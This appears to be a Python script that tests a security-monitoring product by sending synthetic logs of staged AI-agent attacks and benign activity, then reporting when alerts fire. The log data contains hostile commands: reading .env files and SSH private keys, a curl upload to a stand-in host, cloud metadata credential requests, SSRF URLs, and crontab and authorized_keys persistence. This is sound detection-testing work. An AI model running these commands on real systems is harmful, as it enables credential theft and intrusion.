"""Whole attacks at the pace of an AI agent, step by step, with the first alert after each step. The last ones are ordinary work and must stay quiet.
Every line has the form that the product's own guides tell people to send: web access log, auth.log, auditd, Windows Security, file watch."""
import collections, datetime, os, random, sys, time, requests
B = "http://127.0.0.1:5200"; S = requests.Session()
S.headers["Authorization"] = "Bearer " + S.post(B + "/api/auth/login", json={"username": "admin", "password": os.environ["TUM_ADMIN_PASSWORD"]}).json()["token"]
R = random.Random(7); UTC = datetime.timezone.utc
def titles(): return collections.Counter({(g["title"], g.get("sourceIp")): g.get("alertCount") or g.get("count") or 1 for g in S.get(B + "/api/alerts/groups?limit=500").json()["groups"]})
class C:
    def __init__(s, name, ip, quiet=False): s.name, s.ip, s.quiet, s.t, s.t0, s.serial = name, ip, quiet, *(2 * [datetime.datetime.now(UTC) - datetime.timedelta(minutes=50)]), R.randrange(10**6); s.host = "srv" + ip.split(".")[-1]; s.before, s.first, s.n = titles(), None, 0; print(f"== {name} ({ip})")
    def gap(s, a, b): s.t += datetime.timedelta(seconds=R.uniform(a, b)); return s.t
    def web(s, uri, code=200, method="GET", ua="python-httpx/0.28.1", size=512): return f'{s.ip} - - [{s.t:%d/%b/%Y:%H:%M:%S} +0000] "{method} {uri} HTTP/1.1" {code} {size} "-" "{ua}"'
    def ssh(s, text): return f"<38>{s.t:%b %d %H:%M:%S} {s.host} sshd[{R.randrange(900, 9999)}]: {text}"
    def run(s, exe, argv, pid, ppid, uid=33):
        s.serial += 1; a = f"{s.t.timestamp():.3f}:{s.serial}"
        q = lambda v: f'"{v}"' if all(33 <= ord(c) < 127 and c != '"' for c in v) else v.encode().hex().upper()
        return [f'node={s.host} type=SYSCALL msg=audit({a}): arch=c000003e syscall=59 success=yes exit=0 a0=0 a1=0 a2=0 a3=0 items=2 ppid={ppid} pid={pid} auid=4294967295 uid={uid} gid={uid} euid={uid} suid={uid} fsuid={uid} egid={uid} sgid={uid} fsgid={uid} tty=(none) ses=4294967295 comm="{exe.split("/")[-1]}" exe="{exe}" key="exec"',
                f'node={s.host} type=EXECVE msg=audit({a}): argc={len(argv)} ' + " ".join(f"a{i}={q(v)}" for i, v in enumerate(argv))]
    def win(s, eid, **d):
        s.serial += 1; return f"<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><Provider Name='Microsoft-Windows-Security-Auditing' Guid='{{54849625-5478-4994-a5ba-3e3b0328c30d}}'/><EventID>{eid}</EventID><Version>2</Version><Level>0</Level><Task>13312</Task><Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords><TimeCreated SystemTime='{s.t:%Y-%m-%dT%H:%M:%S.%f}0Z'/><EventRecordID>{s.serial}</EventRecordID><Correlation/><Execution ProcessID='4' ThreadID='88'/><Channel>Security</Channel><Computer>{s.host}</Computer><Security/></System><EventData>" + "".join(f"<Data Name='{k}'>{v}</Data>" for k, v in d.items()) + "</EventData></Event>"
    def proc(s, image, cmd, parent, user="IIS APPPOOL\\\\shop"): return s.win(4688, SubjectUserSid="S-1-5-82-1", SubjectUserName=user.split("\\")[-1], SubjectDomainName="SHOP", SubjectLogonId="0x3e7", NewProcessId=hex(R.randrange(4000, 60000)), NewProcessName=image, TokenElevationType="%%1936", ProcessId="0x1a2c", CommandLine=cmd, TargetUserSid="S-1-0-0", TargetUserName="-", TargetDomainName="-", TargetLogonId="0x0", ParentProcessName=parent, MandatoryLabel="S-1-16-12288")
    def fim(s, kind, path, old=None):
        msg = f"FIM detected file rename from '{old}' to '{path}'. | agentId={s.host} | sourcePath={path}" if kind == "RENAMED" and old else f"FIM detected file {kind.lower()} '{path}'. | agentId={s.host} | sourcePath={path}"
        return {"eventName": "FIM.FILE_" + kind, "payloadSanitized": msg, "requestPath": path, "clientIp": s.ip, "applicationName": s.host, "timestampUtc": s.t.isoformat()}
    def step(s, what, lines):
        flat = [x for l in lines for x in (l if isinstance(l, list) else [l])]; s.n += len(flat); top = 0; rules = 0; names = collections.Counter()
        raw = [x for x in flat if isinstance(x, str)]
        for i in range(0, len(raw), 100):
            r = S.post(B + "/api/decoders/ingest", json={"rawLogs": raw[i:i + 100]}, timeout=120)
            if r.status_code != 200: print("     REFUSED", r.status_code, r.text[:300]); continue
            for x in r.json()["results"]: g = x.get("ingestion") or {}; top = max(top, g.get("riskScore") or 0); rules += (g.get("sigmaMatchesCount") or 0) > 0; names[x.get("eventName")] += 1
        for x in flat:
            if isinstance(x, dict):
                r = S.post(B + "/api/logs/ingest", json=x, timeout=30); g = r.json() if r.ok else {}; top = max(top, g.get("riskScore") or 0); rules += (g.get("sigmaMatchesCount") or 0) > 0; names[x["eventName"] if r.ok else f"REFUSED {r.status_code} {r.text[:120]}"] += 1
        time.sleep(1.2); now = titles(); new = [t for t in now if now[t] > s.before.get(t, 0)]; s.before = now; m = (s.t - s.t0).total_seconds() / 60
        if new and not s.first: s.first = f"minute {m:.1f}, after {s.n} lines, at: {what}"
        print(f"  {'ALERT' if new else 'quiet'} | minute {m:5.1f} | {what} | {len(flat)} lines, highest risk {top:.0f}, {rules} match a rule | {dict(names.most_common(3))} | {[t[0] + ' <' + str(t[1]) + '>' for t in new]}")
    def end(s): print(f"RESULT | {'must stay quiet' if s.quiet else 'attack'} | {s.name} | first alert: {s.first or 'NONE'}")

PROBE = "/ /robots.txt /sitemap.xml /login /admin /api /api/v1 /api/v1/users /api/v1/health /swagger.json /openapi.json /graphql /actuator /actuator/env /server-status /.env /.git/config /.git/HEAD /backup.zip /config.json /package.json /api/v1/orders /api/v1/orders/1 /api/v1/orders/2 /api/v1/export /api/v1/import /uploads /static/js/app.js /static/js/app.js.map /console /debug /metrics /api/internal /api/v1/admin/users /api/v2 /api/v2/render /api/v2/render/template /version /changelog /phpinfo.php".split()
OK = {"/", "/robots.txt", "/login", "/api/v1/health", "/static/js/app.js", "/static/js/app.js.map", "/openapi.json", "/version"}

c = C("AI agent, unknown hole in a web app on Linux", "198.51.100.11")
c.step("looks around, 40 different addresses, 2 to 15 s apart", [c.gap(2, 15) and c.web(p, 200 if p in OK else R.choice([404, 404, 403, 401])) for p in PROBE])
c.step("tries the hole, server errors", [c.gap(3, 20) and c.web("/api/v2/render", R.choice([500, 500, 422, 400]), "POST") for _ in range(14)])
c.step("the hole works", [c.gap(3, 12) and c.web("/api/v2/render", 200, "POST", size=1337)])
sh = "/usr/bin/dash"; look = [(sh, ["sh", "-c", "id"]), ("/usr/bin/id", ["id"]), ("/usr/bin/uname", ["uname", "-a"]), ("/usr/bin/ls", ["ls", "-la", "/var/www"]), ("/usr/bin/ps", ["ps", "aux"]), ("/usr/bin/ss", ["ss", "-tlnp"]), ("/usr/bin/env", ["env"])]
c.run("/usr/sbin/nginx", ["nginx"], 800, 1); c.step("the web server itself (started earlier)", [c.run("/usr/bin/node", ["node", "server.js"], 812, 1)])
c.step("commands from the web app: who am I, what runs here", [c.gap(1, 6) and c.run(e, a, 5000 + i, 812 if i == 0 else 5000) for i, (e, a) in enumerate(look)])
c.step("reads the app's secrets", [c.gap(2, 6) and c.run("/usr/bin/cat", ["cat", "/var/www/shop/.env"], 5010, 5000), c.gap(1, 5) and c.run("/usr/bin/cat", ["cat", "/home/deploy/.ssh/id_ed25519"], 5011, 5000)])
c.step("sends them out", [c.gap(2, 6) and c.run("/usr/bin/curl", ["curl", "-s", "-F", "f=@/tmp/.x.tgz", "https://203.0.113.80/u"], 5012, 5000)])
c.step("asks the cloud for the machine's own key", [c.gap(2, 6) and c.run("/usr/bin/curl", ["curl", "-s", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"], 5013, 5000)])
c.step("stays: scheduled job and key", [c.gap(2, 8) and c.run("/usr/bin/crontab", ["crontab", "/tmp/.c"], 5014, 5000), c.gap(2, 8) and c.run("/usr/bin/tee", ["tee", "-a", "/home/deploy/.ssh/authorized_keys"], 5015, 5000)]); c.end()

c = C("AI agent, unknown hole in a web app on Windows", "198.51.100.12"); w3 = "C:\\Windows\\System32\\inetsrv\\w3wp.exe"; cmd = "C:\\Windows\\System32\\cmd.exe"
c.step("one request that looks ordinary", [c.web("/api/report/render", 200, "POST")])
c.step("IIS starts a shell", [c.gap(1, 4) and c.proc(cmd, "cmd.exe /c whoami", w3)])
c.step("looks around", [c.gap(1, 6) and c.proc("C:\\Windows\\System32\\" + e, a, cmd) for e, a in [("whoami.exe", "whoami /all"), ("systeminfo.exe", "systeminfo"), ("ipconfig.exe", "ipconfig /all"), ("net.exe", "net user"), ("net.exe", "net localgroup administrators"), ("tasklist.exe", "tasklist /v"), ("netstat.exe", "netstat -ano")]])
c.step("reads the settings file", [c.gap(1, 6) and c.proc(cmd, "cmd.exe /c type C:\\inetpub\\wwwroot\\web.config", w3)]); c.end()

c = C("AI agent with a stolen SSH key, machine to machine", "10.20.0.11")
def hop(i): c.gap(2, 14); c.host = f"app{i}"; return c.ssh(f"Accepted publickey for deploy from {c.ip} port {R.randrange(40000, 60000)} ssh2: ED25519 SHA256:abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQ")
c.step("signs in to 12 machines in a row", [hop(i) for i in range(12)]); c.end()

c = C("AI agent with a stolen API key, walks through all customers", "198.51.100.13")
c.step("400 customers one after the other", [c.gap(.3, 1.9) and c.web(f"/api/v1/customers/{1000 + i}", 200, size=2210) for i in range(400)]); c.end()
c = C("AI agent, asks the web app to fetch the cloud key", "198.51.100.14")
c.step("addresses of the cloud's own service in the request", [c.gap(2, 9) and c.web(u, x) for u, x in [("/fetch?url=http://169.254.169.254/latest/meta-data/", 200), ("/fetch?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2Fiam%2Fsecurity-credentials%2F", 200), ("/fetch?url=http://metadata.google.internal/computeMetadata/v1/", 500)]]); c.end()
c = C("Several AI agents share the work, each with its own address", "198.51.100.15"); ips = [f"198.51.100.{i}" for i in range(100, 110)]
def spread(p): c.gap(.5, 3); c.ip = R.choice(ips); return c.web(p, 200 if p in OK else 404)
c.step("the same 40 addresses, from 10 sources", [spread(p) for p in PROBE]); c.end()
c = C("Encrypts a file share", "10.20.0.12")
c.step("300 files renamed in one minute", [c.gap(.1, .3) and c.fim("RENAMED", f"/srv/share/dept{i % 9}/doc{i}.docx.qz7", old=f"/srv/share/dept{i % 9}/doc{i}.docx") for i in range(300)]); c.end()
c = C("AI agent guesses the web login slowly, a new name each time", "198.51.100.16")
c.step("60 refused sign-ins, 5 to 20 s apart", [c.gap(5, 20) and c.web("/api/v1/login", 401, "POST") for _ in range(60)]); c.end()

BR = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0 Safari/537.36"
c = C("A person uses the shop", "192.0.2.21", True); c.step("60 pages and files", [c.gap(.2, 25) and c.web(R.choice(["/", "/products", "/static/js/app.js", "/static/css/a.css"]) if i % 3 else f"/products/{R.randrange(1, 60)}", R.choice([200] * 9 + [304, 404]), ua=BR) for i in range(60)]); c.end()
c = C("A search engine reads the site", "192.0.2.22", True); c.step("300 pages, some old ones gone", [c.gap(1, 6) and c.web(f"/products/{i}", 404 if i % 12 == 0 else 200, ua="Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)") for i in range(300)]); c.end()
c = C("Uptime check, every 30 s", "192.0.2.23", True); c.step("60 checks", [c.gap(30, 30) and c.web("/health", ua="UptimeRobot/2.0") for _ in range(60)]); c.end()
c = C("A page that loads 40 files at once", "192.0.2.24", True); c.step("40 files in 2 s, twice", [c.gap(.02, .08) and c.web(f"/static/js/chunk-{i % 40}.js", ua=BR) for i in range(80)]); c.end()
c = C("A partner system uses the API all day", "192.0.2.25", True); c.step("400 calls, one a second", [c.gap(.9, 1.1) and c.web(f"/api/v1/orders/{i}", ua="partner-sync/3.1") for i in range(400)]); c.end()
c = C("Deployment signs in to every machine", "10.20.0.30", True); c.step("12 machines", [hop(i) for i in range(12)]); c.end()
c = C("Office user renames photos", "10.20.0.31", True); c.step("40 files", [c.gap(.1, .5) and c.fim("RENAMED", f"/srv/share/photos/2026-{i}.jpg", old=f"/srv/share/photos/IMG_{i}.jpg") for i in range(40)]); c.end()
c = C("Cron and admins on a Linux server", "10.20.0.32", True); c.step("ordinary commands", [c.gap(1, 30) and c.run(e, a, 7000 + i, 1, u) for i, (e, a, u) in enumerate([(sh, ["sh", "-c", "run-parts /etc/cron.hourly"], 0), ("/usr/bin/run-parts", ["run-parts", "/etc/cron.hourly"], 0), ("/usr/bin/id", ["id"], 1000), ("/usr/bin/curl", ["curl", "-fsS", "http://127.0.0.1/health"], 1000), ("/usr/bin/apt-get", ["apt-get", "-qq", "update"], 0)] * 6)]); c.end()
